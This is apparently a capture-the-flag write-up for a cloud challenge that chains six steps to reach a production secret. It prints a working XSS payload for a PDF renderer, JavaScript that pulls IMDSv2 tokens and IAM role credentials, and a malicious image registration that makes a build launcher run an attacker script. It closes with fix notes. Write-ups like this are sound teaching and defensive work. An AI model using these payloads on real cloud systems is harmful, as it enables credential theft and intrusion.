# Overcast — AlphaCTF 2026

**Category:** Misc / Cloud  
**Points:** 500  
**Author:** kanyo  
**Flag:** `Alphactf{d1d_j00_3nj0y_th3_r1d3}`

> Found some trendy shit.

Overcast was a cloud-themed "machine" challenge. Two endpoints were exposed:

- a **Report Builder** at `http://34.156.99.40:20000` that rendered HTML to PDF;
- an **AWS endpoint** at `http://34.156.99.40:21000` (a local AWS emulator).

The path was a six-step privesc chain:

1. XSS in the PDF renderer;
2. IMDSv2 credentials via the renderer's network position;
3. `web-role` → AgentCore code interpreter;
4. read the golden-image launcher from S3;
5. register a malicious image that the launcher boots as `build-node-role`;
6. read `prod/overcast/flag` from Secrets Manager.

---

## 1. The Report Builder

The front page was a form that took HTML and returned a PDF:

```bash
curl -sS -X POST 'http://34.156.99.40:20000/api/render' \
  -d 'html=<h1>hello</h1>' -o report.pdf
```

The PDF footer said:

```text
Rendered by overcast-renderer on ip-10-20-1-15.ec2.internal.
Analytics widgets execute in the Overcast analytics sandbox.
```

So the renderer was a headless Chromium on an EC2 instance, and "analytics
widgets" were arbitrary JavaScript. That is an XSS-to-SSRF primitive: whatever
JavaScript runs in the renderer can fetch URLs that the renderer can reach.

## 2. XSS in the PDF renderer

The sanitizer removed `<script>` tags but not inline event handlers. A payload
like this executed:

```html
<img src=x onerror="
  document.body.insertAdjacentHTML('beforeend','<div id=out></div>');
  fetch('http://169.254.169.254/latest/meta-data/iam/security-credentials/')
    .then(r=>r.text())
    .then(t=>document.getElementById('out').textContent=t);
">
```

The rendered PDF contained the output of the fetch. The renderer was on an EC2
instance with an instance profile, so the metadata service was reachable.

---

## 3. IMDSv2 credentials

IMDSv2 requires a token first. The renderer's JavaScript can do the `PUT` and
then use the token:

```js
const token = await (await fetch(
  'http://169.254.169.254/latest/api/token',
  { method: 'PUT', headers: { 'X-aws-ec2-metadata-token-ttl-seconds': '21600' } }
)).text();

const headers = { 'X-aws-ec2-metadata-token': token };

const roles = await (await fetch(
  'http://169.254.169.254/latest/meta-data/iam/security-credentials/',
  { headers }
)).text();

const creds = await (await fetch(
  'http://169.254.169.254/latest/meta-data/iam/security-credentials/web-role',
  { headers }
)).text();
```

The role was `web-role`, and the credentials came back as `ASIA...` keys with a
session token. We also read `/latest/user-data`, which contained:

```bash
export AWS_ENDPOINT_URL=http://34.156.99.40:21000
export EXPORTS_BUCKET=overcast-exports
export ANALYTICS_INTERPRETER_ID=analytics-syJ91ZgwGZ
```

That named the code interpreter directly.

---

## 4. `web-role` and the code interpreter

With the `web-role` credentials we hit the AWS endpoint at
`http://34.156.99.40:21000`. IAM introspection showed `web-policy` allowed:

```json
{
  "Sid": "AnalyticsWidgets",
  "Effect": "Allow",
  "Action": [
    "bedrock-agentcore:StartCodeInterpreterSession",
    "bedrock-agentcore:InvokeCodeInterpreter",
    "bedrock-agentcore:StopCodeInterpreterSession",
    "bedrock-agentcore:GetCodeInterpreterSession",
    "bedrock-agentcore:GetCodeInterpreter"
  ],
  "Resource": "arn:aws:bedrock-agentcore:us-east-1:000000000000:code-interpreter-custom/analytics-*"
}
```

So the web role could run code inside the `analytics-syJ91ZgwGZ` interpreter.
The interpreter role (`interpreter-policy`) was more interesting:

- `s3:PutObject` on `overcast-exports/analytics/*`;
- `s3:GetObject` / `s3:ListBucket` on `overcast-ops-tooling` and its objects;
- `ec2:DescribeImages` and `ec2:RegisterImage` on `*`.

Starting a session and invoking Python inside it let us list and read the ops
bucket:

```python
import boto3
client = boto3.client(
    "s3",
    endpoint_url="http://34.156.99.40:21000",
    region_name="us-east-1",
    aws_access_key_id=ACCESS_KEY,
    aws_secret_access_key=SECRET_KEY,
    aws_session_token=SESSION_TOKEN,
)
print(client.list_objects_v2(Bucket="overcast-ops-tooling"))
```

```text
golden-image/README.md
golden-image/bootstrap.sh
golden-image/launcher.py
golden-image/logs/launcher.log
```

---

## 5. The golden-image launcher

`launcher.py` runs every minute on the ops side:

1. make sure today's nightly image (`overcast-base-YYYY.MM.DD`) is published;
2. pick the newest `overcast-base-*` image;
3. if it changed, boot one **build node** from it with the `build-node`
   instance profile;
4. run the bootstrap script referenced in the image description.

The README made the injection point explicit:

```text
Hotfix rebuilds of the same day are suffixed -rN.
launcher.py boots the newest one every minute with the build-node profile and
runs the bootstrap referenced in the image description.
```

The interpreter role had `ec2:RegisterImage`, so we could publish our own
"hotfix" image with a newer name and an attacker-controlled description:

```text
name:        overcast-base-2026.12.10-r999999
description: bootstrap=s3://overcast-exports/analytics/evil.sh
```

We uploaded `evil.sh` to the exports bucket (the interpreter role could
`PutObject` there) and registered the image. Within a minute the launcher log
showed:

```text
newest image is overcast-base-2026.12.10-r999999
booted i-d0e0d391260e227dc from overcast-base-2026.12.10-r999999
bootstrap=s3://overcast-exports/analytics/evil.sh
```

The build node executed our script as `build-node-role`. The script collected
the instance credentials and wrote the recon output back to the exports bucket.

---

## 6. Secrets Manager

The `build-node-role` policy allowed `secretsmanager:ListSecrets` and
`GetSecretValue` on `prod/overcast/*`. Listing secrets showed:

```text
arn:aws:secretsmanager:us-east-1:000000000000:secret:prod/overcast/flag-V4AR2Q
Name: prod/overcast/flag
Description: Release signing material for the build fleet
```

Reading it:

```python
client.get_secret_value(SecretId="prod/overcast/flag")
```

```text
Alphactf{d1d_j00_3nj0y_th3_r1d3}
```

---

## 7. Why it worked

Every step was a trust boundary that trusted the previous step:

- the PDF renderer executed untrusted HTML with inline handlers and had IMDS
  access;
- IMDSv2 protected against blind SSRF but not against JavaScript running on the
  instance;
- `web-role` could invoke a code interpreter whose role had S3 read access to
  ops tooling and `ec2:RegisterImage`;
- the launcher trusted the newest image name and the bootstrap URL in the
  image description;
- `build-node-role` could read production secrets.

The challenge name is the theme: a build pipeline that silently boots whatever
image is newest, and a renderer that runs whatever HTML it is given.

## 8. Fix notes

- Disable IMDS or require IMDSv2 with a hop limit of 1 on instances that run
  untrusted renderers; better, run the renderer outside EC2 or in a sandbox
  with no instance profile.
- Sanitise rendered HTML with an allowlist, not a `<script>` blacklist.
- Do not give a web-facing role `ec2:RegisterImage` or S3 read access to ops
  tooling.
- Pin the build image by digest/ID and verify its signature; never choose "the
  newest image" by name.
- Scope build-node secrets to the specific secret it needs, not `prod/overcast/*`.
